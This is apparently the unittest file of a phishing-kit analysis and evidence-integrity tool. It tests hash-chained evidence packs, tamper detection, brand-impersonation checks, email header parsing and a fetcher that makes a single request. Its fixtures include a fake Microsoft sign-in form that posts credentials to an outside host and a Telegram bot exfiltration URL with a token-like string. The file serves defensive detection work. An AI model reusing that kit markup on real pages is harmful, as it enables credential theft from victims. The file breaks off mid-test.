"""The tests that matter: the evidence pack has to survive being attacked."""

import hashlib
import json
import os
import shutil
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from chainfish import fetch, analyze, deobf, extract, ingest, report, verify
from chainfish.case import Case, sha256_file

KIT = """<html><head><title>Microsoft Sign in</title></head><body>
<form action="https://collect.example/send.php" method="post">
  <input type="email" name="email"><input type="password" name="pass">
</form>
<script>var t="https://api.telegram.org/bot123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw/sendMessage";</script>
</body></html>"""


class CaseTests(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-test-")
        self.case = Case(self.root)
        self.art = self.case.add_bytes(KIT.encode(), source="memory", method="test", label="page")
        self.res = analyze.score_and_verdict(analyze.analyse_document(self.case, self.art, KIT))

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _seal(self):
        payload = {"analysis": self.res.to_dict(), "artefacts": self.case.artefacts}
        report.write_json(self.root, payload)
        self.case.append("report", report_sha256=sha256_file(os.path.join(self.root, "report.json")))
        self.case.seal({})

    def test_artefact_hash_matches_bytes(self):
        path = os.path.join(self.root, "objects", self.art["sha256"])
        self.assertEqual(sha256_file(path), self.art["sha256"])

    def test_ledger_chain_links(self):
        entries = [json.loads(l) for l in open(os.path.join(self.root, "ledger.jsonl")) if l.strip()]
        self.assertGreaterEqual(len(entries), 1)
        self.assertEqual(entries[0]["prev"], "0" * 64)

    def test_verify_passes_on_a_fresh_pack(self):
        self._seal()
        ok, lines = verify.verify_case(self.root)
        self.assertTrue(ok, "\n".join(lines))

    def test_verify_catches_an_edited_object(self):
        self._seal()
        path = os.path.join(self.root, "objects", self.art["sha256"])
        with open(path, "r+b") as fh:
            fh.seek(10)
            fh.write(b"X")
        ok, _ = verify.verify_case(self.root)
        self.assertFalse(ok)

    def test_verify_catches_an_edited_ledger(self):
        self._seal()
        path = os.path.join(self.root, "ledger.jsonl")
        lines = open(path).read().splitlines()
        lines[0] = lines[0].replace('"action": "capture"', '"action": "captured"')
        open(path, "w").write("\n".join(lines) + "\n")
        ok, _ = verify.verify_case(self.root)
        self.assertFalse(ok)

    def test_verify_catches_an_edited_report(self):
        self._seal()
        path = os.path.join(self.root, "report.json")
        data = json.load(open(path))
        data["analysis"]["score"] = 0
        json.dump(data, open(path, "w"))
        ok, _ = verify.verify_case(self.root)
        self.assertFalse(ok)

    def test_evidence_excerpt_is_reproducible(self):
        self._seal()
        ok, lines = verify.verify_case(self.root)
        self.assertTrue(any("evidence excerpts re-derived" in l for l in lines))


class AnalysisTests(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-test-")
        self.case = Case(self.root)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def test_harvest_target_is_found_and_is_cross_origin(self):
        art = self.case.add_bytes(KIT.encode(), source="memory", method="test", label="page")
        res = analyze.analyse_document(self.case, art, KIT, page_url="https://login.example/")
        self.assertEqual(len(res.harvest_targets), 1)
        self.assertTrue(res.harvest_targets[0].cross_origin)
        self.assertEqual(res.harvest_targets[0].transport, "telegram")

    def test_telegram_token_is_extracted(self):
        art = self.case.add_bytes(KIT.encode(), source="memory", method="test", label="page")
        res = analyze.analyse_document(self.case, art, KIT)
        self.assertEqual(len(res.indicators["telegram_bot_tokens"]), 1)

    def test_legit_login_page_on_its_own_domain_is_not_an_impersonation(self):
        page = '<html><head><title>Microsoft account</title></head><body><input type="password" name="p"></body></html>'
        art = self.case.add_bytes(page.encode(), source="memory", method="test", label="page")
        res = analyze.analyse_document(self.case, art, page, page_url="https://login.microsoftonline.com/")
        self.assertEqual(res.page["brands_claimed"], [])

    def test_impersonation_fires_off_domain(self):
        page = '<html><head><title>Microsoft account</title></head><body><input type="password" name="p"></body></html>'
        art = self.case.add_bytes(page.encode(), source="memory", method="test", label="page")
        res = analyze.analyse_document(self.case, art, page, page_url="https://micros0ft-verify.example/")
        self.assertIn("microsoft", res.page["brands_claimed"])

    def test_no_context_means_no_kit_verdict(self):
        page = '<html><head><title>Sign in</title></head><body><input type="password" name="p"><script>document.cookie</script></body></html>'
        art = self.case.add_bytes(page.encode(), source="memory", method="test", label="page")
        res = analyze.score_and_verdict(analyze.analyse_document(self.case, art, page))
        self.assertLessEqual(res.score, 25)
        self.assertIn(res.verdict, ("weak-signal", "no-signal"))

    def test_eml_sender_infrastructure(self):
        eml = (b"From: Bank <alert@bank-secure.example>\n"
               b"Return-Path: <bounce@other.example>\n"
               b"Subject: Verify\nMessage-ID: <1@mail.example>\n"
               b"Received: from mx.example (mx.example [203.0.113.9]) by inbox.example; Mon, 1 Jan 2026 00:00:00 +0000\n"
               b"Authentication-Results: inbox.example; spf=fail dkim=none dmarc=fail\n"
               b"Content-Type: text/html\n\n<html><body><a href='https://collect.example/x'>go</a></body></html>")
        art = self.case.add_bytes(eml, source="memory", method="test", label="message")
        res = analyze.analyse_message(self.case, art, eml)
        self.assertEqual(res.sender["from_domain"], "bank-secure.example")
        self.assertEqual(res.sender["originating_ip"], "203.0.113.9")
        codes = {f.code for f in res.findings}
        self.assertIn("identity-return-path", codes)
        self.assertIn("auth-dmarc", codes)


    def test_the_auth_verdicts_are_the_header_quoted_not_a_lookup(self):
        """The limits say SPF, DKIM and DMARC are quoted from the receiving server's
        header, not recomputed. Proven three ways on one message: with the header
        reporting failures the findings name exactly those values; with the same
        message and a passing header there are none, which no recomputation could
        produce from identical bytes; and the whole analysis runs with the resolver
        and the socket layer replaced by a raise, so nothing could have been looked up.
        """
        import socket as socket_mod

        base = (b"From: Bank <alert@bank-secure.example>\n"
                b"Return-Path: <bounce@bank-secure.example>\n"
                b"Subject: Verify\nMessage-ID: <2@bank-secure.example>\n"
                b"Received: from mx.example (mx.example [203.0.113.9]) by inbox.example; Mon, 1 Jan 2026 00:00:00 +0000\n"
                b"Content-Type: text/html\n\n<html><body><a href='https://bank-secure.example/x'>go</a></body></html>")
        failing = base.replace(b"Subject: Verify\n",
                               b"Subject: Verify\nAuthentication-Results: inbox.example; spf=softfail dkim=none dmarc=fail\n")
        passing = base.replace(b"Subject: Verify\n",
                               b"Subject: Verify\nAuthentication-Results: inbox.example; spf=pass dkim=pass dmarc=pass\n")

        def network_is_a_failure(*a, **k):
            raise AssertionError("the message path tried to reach the network")

        original = (socket_mod.getaddrinfo, socket_mod.socket, socket_mod.create_connection)
        socket_mod.getaddrinfo = network_is_a_failure
        socket_mod.socket = network_is_a_failure
        socket_mod.create_connection = network_is_a_failure
        try:
            art = self.case.add_bytes(failing, source="memory", method="test", label="message")
            res = analyze.analyse_message(self.case, art, failing)
            by_code = {f.code: f for f in res.findings}
            self.assertEqual(by_code["auth-spf"].title, "SPF reported as softfail")
            self.assertEqual(by_code["auth-dkim"].title, "DKIM reported as none")
            self.assertEqual(by_code["auth-dmarc"].title, "DMARC reported as fail")
            self.assertIn("spf=softfail", by_code["auth-spf"].why)

            art2 = self.case.add_bytes(passing, source="memory", method="test", label="message")
            res2 = analyze.analyse_message(self.case, art2, passing)
            self.assertEqual([f.code for f in res2.findings if f.code.startswith("auth-")], [],
                             "a passing header produced an authentication finding")
        finally:
            socket_mod.getaddrinfo, socket_mod.socket, socket_mod.create_connection = original

    def test_an_ordinary_message_is_extracted_and_left_quiet(self):
        """The limits say the message path extracts infrastructure and stays quiet
        on ordinary mail. Both halves, on one ordinary receipt: aligned
        authentication, the sender's own links, no credential form. It must return
        no-signal with no findings and no harvest target, while still recording the
        sender domain, the originating IP and the three verdicts it was given -
        a path that went quiet by extracting nothing would pass a test that only
        looked at the verdict.
        """
        eml = (b"From: Northwind Receipts <receipts@northwind.example>\n"
               b"Return-Path: <bounce@northwind.example>\n"
               b"Subject: Your order NW-1042 has shipped\nMessage-ID: <9@northwind.example>\n"
               b"Received: from mx.northwind.example (mx.northwind.example [198.51.100.7]) "
               b"by inbox.example; Mon, 1 Jan 2026 00:00:00 +0000\n"
               b"Authentication-Results: inbox.example; spf=pass smtp.mailfrom=northwind.example; "
               b"dkim=pass header.d=northwind.example; dmarc=pass header.from=northwind.example\n"
               b"Content-Type: text/html\n\n<html><body><p>Your order has shipped. Track it at "
               b"<a href='https://northwind.example/orders/NW-1042'>northwind.example</a>.</p>"
               b"<p>Questions? Reply to this email.</p></body></html>")
        art = self.case.add_bytes(eml, source="memory", method="test", label="message")
        res = analyze.analyse_message(self.case, art, eml)
        self.assertEqual(res.verdict, "no-signal")
        self.assertEqual([f.code for f in res.findings], [])
        self.assertEqual(getattr(res, "harvest", []), [])
        self.assertEqual(res.sender["from_domain"], "northwind.example")
        self.assertEqual(res.sender["originating_ip"], "198.51.100.7")
        self.assertIn("spf=pass", res.sender["authentication_results"])
        self.assertIn("dkim=pass", res.sender["authentication_results"])
        self.assertIn("dmarc=pass", res.sender["authentication_results"])

class ExtractionTests(unittest.TestCase):
    def test_deobfuscation_layers(self):
        text = 'var a="\\x68\\x74\\x74\\x70";var b=atob("aHR0cHM6Ly9leGFtcGxlLm9yZy8=");'
        layers = dict(deobf.layers(text))
        self.assertIn("https://example.org/", layers["decoded-1"])

    def test_url_classification(self):
        info = extract.classify("http://203.0.113.5/login.php")
        self.assertTrue(info["is_ip"])
        self.assertTrue(info["php_endpoint"])

    def test_defang(self):
        self.assertEqual(extract.defang("https://evil.example/x"), "hxxps://evil[.]example/x")

    def test_domains_ignore_code_noise(self):
        found = [d for _, d in extract.domains("window.location.hash.substr(1) and evil-login.top")]
        self.assertIn("evil-login.top", found)
        self.assertNotIn("hash.substr", found)

    def test_sniff(self):
        self.assertEqual(ingest.sniff(b"Received: from x\nFrom: a@b\n\nbody"), "eml")
        self.assertEqual(ingest.sniff(b"<html><body></body></html>"), "html")




class ServerFactsTests(unittest.TestCase):
    """What the server showed at capture time, and how it was asked.

    A page can be changed or taken down minutes later. The address and the
    certificate are the provenance that survives, so each one has to be recorded
    with the method that produced it - a fingerprint with no method line is a
    number nobody can check - and a certificate that fails validation has to be
    kept and labelled rather than dropped.
    """

    def test_the_digest_is_the_bytes_that_were_presented(self):
        der = b"not really a certificate, but the bytes are what get hashed"
        facts = fetch._cert_facts(None, der)
        self.assertEqual(facts["sha256_der"], hashlib.sha256(der).hexdigest())

    def test_the_module_imports_where_ssl_does_not_exist(self):
        """The browser console runs this package under Pyodide, which has no ssl.

        A top-level `import ssl` took the whole console down with
        ModuleNotFoundError even for a run that never fetched anything, so the
        import belongs inside the one function that needs it. This test is the
        guard: block ssl, import the package, and require it to work.
        """
        import builtins
        import subprocess
        code = (
            "import builtins\n"
            "real = builtins.__import__\n"
            "def fake(name, *a, **k):\n"
            "    if name == 'ssl': raise ModuleNotFoundError(\"No module named 'ssl'\")\n"
            "    return real(name, *a, **k)\n"
            "builtins.__import__ = fake\n"
            "import chainfish.fetch, chainfish.cli, chainfish.analyze\n"
            "print('ok')\n"
        )
        here = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        result = subprocess.run([sys.executable, "-c", code], cwd=here, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr[-400:])
        self.assertIn("ok", result.stdout)

    def test_a_plain_http_url_records_the_resolver_answer_and_sends_nothing(self):
        import socket as socket_mod
        original = socket_mod.getaddrinfo
        socket_mod.getaddrinfo = lambda *a, **k: [(2, 1, 6, "", ("93.184.216.34", 80))]
        try:
            facts = fetch.server_facts("http://example.invalid/")
        finally:
            socket_mod.getaddrinfo = original
        self.assertEqual(facts["endpoint"], "example.invalid:80")
        self.assertEqual(facts["resolved"], ["93.184.216.34"])
        self.assertIn("no application data sent", facts["method"])
        self.assertIsNone(facts["tls"])

    def test_a_fetch_asks_for_the_page_once_and_nothing_the_page_points_at(self):
        """The limits say --fetch makes one GET and never follows what the page contains.

        Proven against a local server that counts every request: a page carrying a
        script src, an image src and a link must produce exactly one request, for the
        page itself. Python runs no JavaScript either way, but a fetcher that pulled
        subresources would make the same network contact a browser does, which is the
        behaviour the sentence promises is absent.
        """
        import http.server
        import threading

        seen = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                seen.append(self.path)
                body = {
                    "/page.html": b'<html><head><script src="/evil.js"></script></head>'
                                  b'<body><img src="/pixel.png"><a href="/next.html">x</a></body></html>',
                    "/evil.js": b"window.x=1",
                    "/pixel.png": b"\x89PNG",
                    "/next.html": b"<html>next</html>",
                }.get(self.path, b"")
                code = 200 if body else 404
                self.send_response(code)
                self.send_header("Content-Type", "text/html")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        original = fetch._check_host
        fetch._check_host = lambda url: None
        try:
            hops, body, _headers = fetch.get("http://127.0.0.1:%d/page.html" % port)
        finally:
            fetch._check_host = original
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

        self.assertEqual(seen, ["/page.html"], "the fetch asked for something the page only points at")
        self.assertEqual(len(hops), 1)
        self.assertEqual(hops[0]["status"], 200)
        self.assertIn(b"<script src=", body)
        self.assertNotIn("/evil.js", [h["url"] for h in hops])

    def test_a_fetch_follows_a_redirect_but_still_asks_for_nothing_else(self):
        import http.server
        import threading

        seen = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                seen.append(self.path)
                if self.path == "/r":
                    self.send_response(302)
                    self.send_header("Location", "/page.html")
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return
                body = b'<html><body><script src="/evil.js"></script>end</body></html>'
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        port = server.server_address[1]
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        original = fetch._check_host
        fetch._check_host = lambda url: None
        try:
            hops, _body, _headers = fetch.get("http://127.0.0.1:%d/r" % port)
        finally:
            fetch._check_host = original
            server.shutdown()
            server.server_close()
            thread.join(timeout=5)

        self.assertEqual(seen, ["/r", "/page.html"])
        self.assertEqual([h["status"] for h in hops], [302, 200])

    def test_a_certificate_that_does_not_validate_is_recorded_not_raised(self):
        import ssl as ssl_mod
        import socket as socket_mod

        def refuse(*a, **k):
            raise ssl_mod.SSLCertVerificationError("certificate verify failed: self signed certificate")

        original_conn = socket_mod.create_connection
        socket_mod.create_connection = refuse
        try:
            facts = fetch.server_facts("https://phish.example/")
        finally:
            socket_mod.create_connection = original_conn
        self.assertFalse(facts["verified"])
        self.assertIn("self signed", facts["verify_error"])
        # the second handshake failed too, so nothing was read: the method must not
        # claim a certificate it does not hold, and the failure is written down
        self.assertIn("second handshake also failed", facts["verify_error"])
        self.assertNotIn("validation off", facts["method"])
        self.assertIsNone(facts["certificate_der"])


if __name__ == "__main__":
    unittest.main()


class PageNumberTests(unittest.TestCase):
    def test_the_page_numbers_match_the_committed_eval(self):
        import subprocess, sys, os
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        result = subprocess.run([sys.executable, os.path.join(root, "scripts", "check_page.py")],
                                cwd=root, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class AnchorTests(unittest.TestCase):
    """The edge of a hash chain, and what the anchor does about it."""

    def setUp(self):
        from chainfish import anchor
        self.anchor = anchor
        self.root = tempfile.mkdtemp(prefix="cf-anchor-test-")
        self.case = Case(self.root)
        art = self.case.add_bytes(KIT.encode(), source="memory", method="test", label="page")
        res = analyze.score_and_verdict(analyze.analyse_document(self.case, art, KIT))
        payload = {"analysis": res.to_dict(), "artefacts": self.case.artefacts}
        report.write_json(self.root, payload)
        self.case.append("report", report_sha256=sha256_file(os.path.join(self.root, "report.json")))
        self.case.seal({})
        self.anchor_path = os.path.join(self.root, "anchors.jsonl")
        self.anchor.append(self.anchor_path, self.root, self.case.case_id,
                           sha256_file(os.path.join(self.root, "manifest.json")),
                           len(self.case.artefacts), self.case._seq)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _reseal(self):
        """An attacker with write access to the pack: recompute every hash."""
        from chainfish.case import GENESIS, entry_hash
        manifest_sha = sha256_file(os.path.join(self.root, "manifest.json"))
        ledger = os.path.join(self.root, "ledger.jsonl")
        entries = [json.loads(l) for l in open(ledger) if l.strip()]
        prev = GENESIS
        for entry in entries:
            entry.pop("hash", None)
            entry["prev"] = prev
            if entry.get("action") == "seal":
                entry["manifest_sha256"] = manifest_sha
            if entry.get("action") == "report":
                entry["report_sha256"] = sha256_file(os.path.join(self.root, "report.json"))
            entry["hash"] = entry_hash(entry)
            prev = entry["hash"]
        with open(ledger, "w") as fh:
            for entry in entries:
                fh.write(json.dumps(entry, sort_keys=True) + "\n")

    def test_an_anchored_pack_verifies(self):
        ok, lines = self.anchor.verify_anchor(self.root, self.anchor_path)
        self.assertTrue(ok, "\n".join(lines))

    def test_the_chain_alone_accepts_a_resealed_pack(self):
        # not a defect: this is the exact edge the anchor exists for, kept as a
        # test so the claim cannot quietly stop being true in either direction
        path = os.path.join(self.root, "report.json")
        data = json.load(open(path))
        data["analysis"]["score"] = 0
        json.dump(data, open(path, "w"), indent=2)
        self._reseal()
        self.assertTrue(verify.verify_case(self.root)[0])
        self.assertFalse(self.anchor.verify_anchor(self.root, self.anchor_path)[0])

    def test_an_entry_removed_from_the_anchor_file_is_caught(self):
        kept = [e for e in self.anchor.read_anchors(self.anchor_path)
                if str(e.get("case")) != self.case.case_id]
        with open(self.anchor_path, "w") as fh:
            for entry in kept:
                fh.write(json.dumps(entry, sort_keys=True) + "\n")
        ok, lines = self.anchor.verify_anchor(self.root, self.anchor_path)
        self.assertFalse(ok)
        self.assertTrue(any("no anchor entry" in line for line in lines), "\n".join(lines))

    def test_an_edited_anchor_entry_is_caught(self):
        entries = self.anchor.read_anchors(self.anchor_path)
        entries[-1]["root"] = "0" * 64
        with open(self.anchor_path, "w") as fh:
            for entry in entries:
                fh.write(json.dumps(entry, sort_keys=True) + "\n")
        ok, lines = self.anchor.verify_anchor(self.root, self.anchor_path)
        self.assertFalse(ok)
        self.assertTrue(any("contents do not hash" in line for line in lines), "\n".join(lines))


class AnchorGuardTests(unittest.TestCase):
    """The ways an anchor can be made meaningless, refused before it happens."""

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-anchor-guard-")
        self.sample = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                                   "samples", "office365-demo.html")

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _run(self, *args):
        from chainfish import cli
        import io, contextlib
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = cli.main(list(args))
        return code, buf.getvalue()

    def test_an_anchor_inside_the_case_is_refused(self):
        case_dir = os.path.join(self.root, "case")
        code, output = self._run("analyze", self.sample, "--out", case_dir, "--quiet",
                                 "--anchor", os.path.join(case_dir, "anchors.jsonl"))
        self.assertEqual(code, 2, output)
        self.assertIn("Refusing to write the anchor inside the case", output)
        self.assertFalse(os.path.exists(os.path.join(case_dir, "anchors.jsonl")))

    def test_an_anchor_path_that_cannot_be_written_is_an_error_not_a_traceback(self):
        # a directory where the anchor file should go: the write fails, and the tool
        # has to say so and stop rather than finish a case whose anchor is missing
        blocked = os.path.join(self.root, "anchors.jsonl")
        os.makedirs(blocked)
        code, output = self._run("analyze", self.sample, "--out", os.path.join(self.root, "case"),
                                 "--quiet", "--anchor", blocked)
        self.assertEqual(code, 2, output)
        self.assertIn("the anchor could not be written", output)

    def test_an_anchor_outside_the_case_is_written_and_checks(self):
        anchor_path = os.path.join(self.root, "anchors.jsonl")
        case_dir = os.path.join(self.root, "case")
        code, output = self._run("analyze", self.sample, "--out", case_dir, "--quiet",
                                 "--anchor", anchor_path)
        self.assertEqual(code, 0, output)
        self.assertTrue(os.path.exists(anchor_path))
        code, output = self._run("verify", case_dir, "--anchor", anchor_path)
        self.assertEqual(code, 0, output)


class BrandFoldingTests(unittest.TestCase):
    """A brand mangled with diacritics is still that brand."""

    def test_the_registrable_domain_keeps_the_label_under_a_country_second_level(self):
        cases = {
            "www.paypal.co.uk": "paypal.co.uk",
            "paypal.co.uk": "paypal.co.uk",
            "shop.example.com.au": "example.com.au",
            "a.b.example.com": "example.com",
            "paypal.co.uk.example.com": "example.com",
            "paypal-login.co.uk": "paypal-login.co.uk",
            "example.test": "example.test",
        }
        for host, want in cases.items():
            self.assertEqual(extract.registrable(host), want, host)

    def test_a_brand_country_domain_is_not_an_impersonation(self):
        """PayPal's own UK sign-in and Google's own India sign-in are the brands' own.

        Both were reported as "the host names a brand that does not own it" at
        severity 5, because the registrable domain came back as the bare "co.uk"
        and "co.in" and the label carrying the brand was thrown away. A stranger
        testing the tool on PayPal UK read that PayPal was the impostor.
        """
        html = ("<html><head><title>Log in</title></head><body>"
                "<form method='post' action='%s'><input type='email' name='e'>"
                "<input type='password' name='p'><button>Log In</button></form></body></html>")
        for host in ("https://www.paypal.co.uk/signin", "https://accounts.google.co.in/signin"):
            d = tempfile.mkdtemp(); case = Case(d)
            art = case.add_bytes((html % host).encode(), source=host, method="test", label="page")
            res = analyze.analyse_document(case, art, html % host, page_url=host)
            self.assertNotIn("host-claims-brand", {f.code for f in res.findings},
                             "%s is the brand's own country domain" % host)

    def test_a_brand_label_under_a_host_that_merely_contains_it_still_fires(self):
        """The negative cases of the country-domain rule, which is where it earns its keep."""
        html = ("<html><head><title>Log in</title></head><body>"
                "<form method='post' action='%s'><input type='email' name='e'>"
                "<input type='password' name='p'><button>Log In</button></form></body></html>")
        for host in ("https://paypal.co.uk.attacker.example/signin",
                     "https://paypal-login.co.uk/signin",
                     "https://paypal.co.uk.example.com/signin"):
            d = tempfile.mkdtemp(); case = Case(d)
            art = case.add_bytes((html % host).encode(), source=host, method="test", label="page")
            res = analyze.analyse_document(case, art, html % host, page_url=host)
            self.assertIn("host-claims-brand", {f.code for f in res.findings},
                          "%s names PayPal without owning it" % host)

    def test_a_diacritic_mangled_brand_is_still_found(self):
        from chainfish import brands
        self.assertIn("trezor", brands.matches("Trez\u00f5r\u00ae Br\u00efdge\u00ae | Secure Crypto Management",
                                                "treser-bridge.pages.dev"))

    def test_the_real_brand_owning_the_host_is_not_an_impersonation(self):
        from chainfish import brands
        self.assertEqual(brands.matches("Trez\u00f5r Br\u00efdge", "trezor.io"), [])

    def test_folding_does_not_invent_a_brand(self):
        from chainfish import brands
        self.assertEqual(brands.matches("Jiu-Jitsu in Bridport", "jiu-jitsuinbridport.blogspot.pt"), [])


class EngineSyncTests(unittest.TestCase):
    """The page runs the copy in docs/engine; the copy has to be the package."""

    def test_the_shipped_engine_matches_the_package(self):
        import subprocess
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        result = subprocess.run([sys.executable, os.path.join(root, "scripts", "check_engine_sync.py")],
                                cwd=root, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class InputRefusalTests(unittest.TestCase):
    """A mistyped input gets a sentence, not a traceback and not a clean bill."""

    def setUp(self):
        from chainfish import cli
        self.cli = cli
        self.root = tempfile.mkdtemp(prefix="cf-in-")
        self.empty = os.path.join(self.root, "empty.html")
        open(self.empty, "wb").close()
        self.dir = os.path.join(self.root, "a-directory")
        os.makedirs(self.dir)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _run(self, target):
        cwd = os.getcwd()
        work = tempfile.mkdtemp(prefix="cf-cwd-")
        os.chdir(work)
        try:
            return self.cli.main(["analyze", target, "--quiet"])
        finally:
            os.chdir(cwd)
            shutil.rmtree(work, ignore_errors=True)

    def test_an_empty_file_is_refused_rather_than_called_clean(self):
        self.assertEqual(self._run(self.empty), 2)

    def test_a_directory_is_refused_without_a_traceback(self):
        self.assertEqual(self._run(self.dir), 2)


class EncodingTests(unittest.TestCase):
    """A page saved as UTF-16 is the same page, and its evidence must still verify."""

    PAGE = ('<html><head><title>Sign in</title></head><body>'
            '<form action="https://collect.example/send.php" method="post">'
            '<input type="email" name="email"><input type="password" name="pass">'
            '</form></body></html>')

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-enc-")

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def test_bom_decides_the_encoding_and_nothing_else_does(self):
        self.assertEqual(ingest.decode_text(self.PAGE.encode("utf-8"))[1], "utf-8")
        self.assertEqual(ingest.decode_text(self.PAGE.encode("utf-16"))[1], "utf-16")
        self.assertEqual(ingest.decode_text(self.PAGE.encode("utf-8-sig"))[1], "utf-8-sig")
        self.assertEqual(ingest.decode_text(self.PAGE.encode("utf-16"))[0].count("password"), 1)

    def test_a_utf16_page_keeps_its_evidence_verifiable(self):
        path = os.path.join(self.root, "utf16.html")
        with open(path, "wb") as fh:
            fh.write(self.PAGE.encode("utf-16"))
        case = Case(self.root)
        art = case.add_bytes(open(path, "rb").read(), source=path, method="test", label="page")
        text, _enc = ingest.decode_text(open(path, "rb").read())
        res = analyze.score_and_verdict(analyze.analyse_document(case, art, text))
        self.assertTrue(any(f.code == "form-harvest" for f in res.findings))
        self.assertGreaterEqual(res.score, 15, res.headline)


class FormOriginTests(unittest.TestCase):
    """Without the page's own address, a named action host is not a same-site post."""

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-org-")
        self.case = Case(self.root)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _score(self, page, page_url=None):
        art = self.case.add_bytes(page.encode(), source="memory", method="test", label="page")
        return analyze.score_and_verdict(analyze.analyse_document(self.case, art, page, page_url=page_url))

    PAGE = ('<html><body><form action="https://collect.example/send.php" method="post">'
            '<input name="email"><input type="password" name="pass"></form></body></html>')

    def test_a_named_host_with_no_page_address_counts_as_leaving_the_page(self):
        res = self._score(self.PAGE)
        self.assertTrue(any(t.origin_unknown for t in res.harvest_targets))
        self.assertGreaterEqual(res.score, 15)
        self.assertNotIn("Nothing in this document looks like a phishing kit", res.headline)

    def test_giving_the_page_address_settles_it_as_same_origin(self):
        res = self._score(self.PAGE, page_url="https://collect.example/login")
        self.assertFalse(any(t.origin_unknown for t in res.harvest_targets))
        self.assertFalse(any(t.cross_origin for t in res.harvest_targets))


class CaseRootTests(unittest.TestCase):
    """Two analyses in the same second are two packs, not one mixed pack."""

    def test_a_second_analysis_in_the_same_second_gets_its_own_directory(self):
        from chainfish import cli
        cwd = os.getcwd()
        work = tempfile.mkdtemp(prefix="cf-root-")
        os.chdir(work)
        try:
            first = cli._new_case_root(None)
            second = cli._new_case_root(None)
            self.assertNotEqual(first, second)
            self.assertTrue(os.path.isdir(first) and os.path.isdir(second))
        finally:
            os.chdir(cwd)
            shutil.rmtree(work, ignore_errors=True)


class WorktreeIndexTests(unittest.TestCase):
    """A file git calls clean whose bytes differ from its blob is the silent omission."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_worktree_matches_index.py")

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-wt-")
        self.env = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@example.com",
                        GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@example.com")
        self._git("init", "-q", ".")
        self._git("config", "core.autocrlf", "true")
        os.makedirs(os.path.join(self.root, "scripts"))
        shutil.copy(self.GUARD, os.path.join(self.root, "scripts"))
        shutil.copy(os.path.join(os.path.dirname(self.GUARD), "atomic_io.py"),
                    os.path.join(self.root, "scripts"))
        self.path = os.path.join(self.root, "notes.txt")
        with open(self.path, "wb") as fh:
            fh.write(b"one\ntwo\nthree\n")
        self._git("add", "notes.txt")
        self._git("commit", "-q", "-m", "seed")

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _git(self, *args):
        import subprocess
        result = subprocess.run(["git", "-C", self.root] + list(args), capture_output=True,
                                text=True, env=self.env)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        return result.stdout

    def _guard(self):
        import subprocess
        return subprocess.run([sys.executable, os.path.join(self.root, "scripts",
                                                            "check_worktree_matches_index.py")],
                              cwd=self.root, capture_output=True, text=True)

    def test_a_clean_tree_passes(self):
        self.assertEqual(self._guard().returncode, 0)

    def test_a_crlf_only_rewrite_passes_because_that_difference_is_gits(self):
        with open(self.path, "wb") as fh:
            fh.write(b"one\r\ntwo\r\nthree\r\n")
        self.assertEqual(self._guard().returncode, 0)

    def test_a_change_git_cannot_see_fails_by_name(self):
        self._git("update-index", "--assume-unchanged", "notes.txt")
        with open(self.path, "wb") as fh:
            fh.write(b"one\ntwo\nthref\n")  # one character, same length
        result = self._guard()
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("notes.txt", result.stderr)

    def test_restoring_it_passes_again(self):
        self._git("update-index", "--assume-unchanged", "notes.txt")
        with open(self.path, "wb") as fh:
            fh.write(b"one\ntwo\nthref\n")
        self.assertEqual(self._guard().returncode, 1)
        self._git("update-index", "--no-assume-unchanged", "notes.txt")
        # Restored by writing the blob's own bytes, not by asking git to check the file
        # out. `checkout --` skipped the write because its stat cache said the path was
        # unchanged (macOS), and `checkout-index -f` still left a difference Windows
        # called an edit. Writing the bytes removes git's opinion from the test.
        import subprocess
        blob = subprocess.run(["git", "-C", self.root, "cat-file", "blob", "HEAD:notes.txt"],
                              capture_output=True).stdout
        with open(self.path, "wb") as fh:
            fh.write(blob)
        self.assertEqual(self._guard().returncode, 0)

    def test_every_tracked_file_is_the_blob_the_index_holds(self):
        import subprocess
